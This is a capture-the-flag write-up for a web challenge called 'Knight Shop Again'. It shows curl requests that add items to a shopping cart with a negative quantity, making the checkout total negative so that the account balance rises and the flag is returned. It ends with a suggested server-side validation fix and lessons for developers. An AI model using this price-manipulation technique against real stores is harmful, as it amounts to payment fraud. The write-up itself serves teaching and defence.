# Knight Shop Again - Writeup

**Challenge:** Knight Shop Again
**Category:** Web
**Author:** TareqAhamed (0xt4req)

---

## TL;DR

The shopping cart accepted negative quantities, letting us "sell" items we didn't own and get free money. Buy the fancy sword, get the flag.

---

## The Challenge

We're given a link to "Knight Shop" - a medieval e-commerce site selling swords, helmets, shields, and other knightly gear. The goal? Find the flag hidden somewhere in this app.

## Initial Recon

First things first - let's see what we're dealing with. Hitting the main page shows it's a React app with an Express backend:

```
X-Powered-By: Express
```

Time to dig into the JavaScript to find the API endpoints. After pulling apart the minified JS file, I found these juicy endpoints:

```
/api/auth/register
/api/auth/login
/api/auth/me
/api/cart
/api/products
/api/checkout
/api/orders
```

And here's the money shot - a string buried in the JS:

```
"Purchase successful! Your flag: "
```

So the flag comes after a successful checkout. Got it.

## Exploring the Shop

Let's check out what's for sale:

```bash
curl http://23.239.26.112:8087/api/products
```

```json
[
  {"id": 1, "name": "Knight Helmet", "price": 75.99},
  {"id": 2, "name": "Battle Sword", "price": 89.99},
  {"id": 3, "name": "Shield of Valor", "price": 95.50},
  {"id": 4, "name": "Chainmail Armor", "price": 120.00},
  {"id": 5, "name": "Royal Banner", "price": 65.00},
  {"id": 6, "name": "Legendary Excalibur", "price": 199.99,
   "description": "The sword of legends - contains ancient secrets"}
]
```

That Excalibur description screams "FLAG IS HERE" - but it costs 199.99.

## The Problem

Created an account:

```bash
curl -X POST http://23.239.26.112:8087/api/auth/register \
  -H "Content-Type: application/json" \
  -d '{"username":"hacker","password":"password123"}'
```

```json
{"success": true, "username": "hacker", "balance": 50}
```

We start with 50 coins. Excalibur costs 199.99. Classic CTF "you can't afford the thing you need" situation.

Tried to checkout with Excalibur in cart:

```json
{"error": "Insufficient balance"}
```

## Finding the Bug

Time to poke at the cart API. What if we try some... unconventional inputs?

```bash
# Adding item with NEGATIVE quantity
curl -X POST http://23.239.26.112:8087/api/cart \
  -H "Content-Type: application/json" \
  -d '{"productId": 1, "quantity": -10}'
```

```json
{"success": true}
```

Wait... that worked? No validation on negative quantities? Let's see what the cart looks like now:

```json
[
  {
    "id": 6,
    "name": "Legendary Excalibur",
    "price": 199.99,
    "quantity": 1
  },
  {
    "id": 1,
    "name": "Knight Helmet",
    "price": 75.99,
    "quantity": -10
  }
]
```

## The Math (aka The Exploit)

Here's where it gets fun. The cart total is calculated as:

```
Excalibur:  1 x 199.99  =  +199.99
Helmet:   -10 x  75.99  =  -759.90
                        -----------
Total:                    -559.71
```

A **negative total**!

Think about what happens during checkout:
```
new_balance = old_balance - total
new_balance = 50 - (-559.71)
new_balance = 50 + 559.71
new_balance = 609.71
```

We're not paying for things - we're getting PAID!

## Getting the Flag

```bash
curl -X POST http://23.239.26.112:8087/api/checkout \
  -H "Content-Type: application/json" \
  -b cookies.txt \
  -d '{}'
```

```json
{
  "success": true,
  "balance": 609.71,
  "total": "-559.71",
  "flag": "KCTF{kn1ght_c0up0n_m4st3r_2026}"
}
```

## Flag

```
KCTF{kn1ght_c0up0n_m4st3r_2026}
```

---

## What Went Wrong (For Developers)

This is a classic **input validation failure**. The backend trusted user input without checking if the quantity made sense.

**The vulnerable code probably looked something like:**
```javascript
app.post('/api/cart', (req, res) => {
  const { productId, quantity } = req.body;
  // No validation! Just trusts whatever quantity is sent
  addToCart(userId, productId, quantity);
});
```

**The fix is simple:**
```javascript
app.post('/api/cart', (req, res) => {
  const { productId, quantity } = req.body;

  // Validate quantity is a positive integer
  if (!Number.isInteger(quantity) || quantity <= 0) {
    return res.status(400).json({ error: "Invalid quantity" });
  }

  addToCart(userId, productId, quantity);
});
```

## Lessons Learned

1. **Never trust user input** - especially for financial calculations
2. **Validate on the server side** - client-side validation can be bypassed
3. **Test edge cases** - negative numbers, zero, decimals, huge numbers
4. **Think like an attacker** - "what's the worst input someone could send?"

---

## Tools Used

- `curl` - for API requests
- `jq` - for pretty JSON output
- A healthy distrust of input validation

---

*GG to TareqAhamed for a fun challenge!*
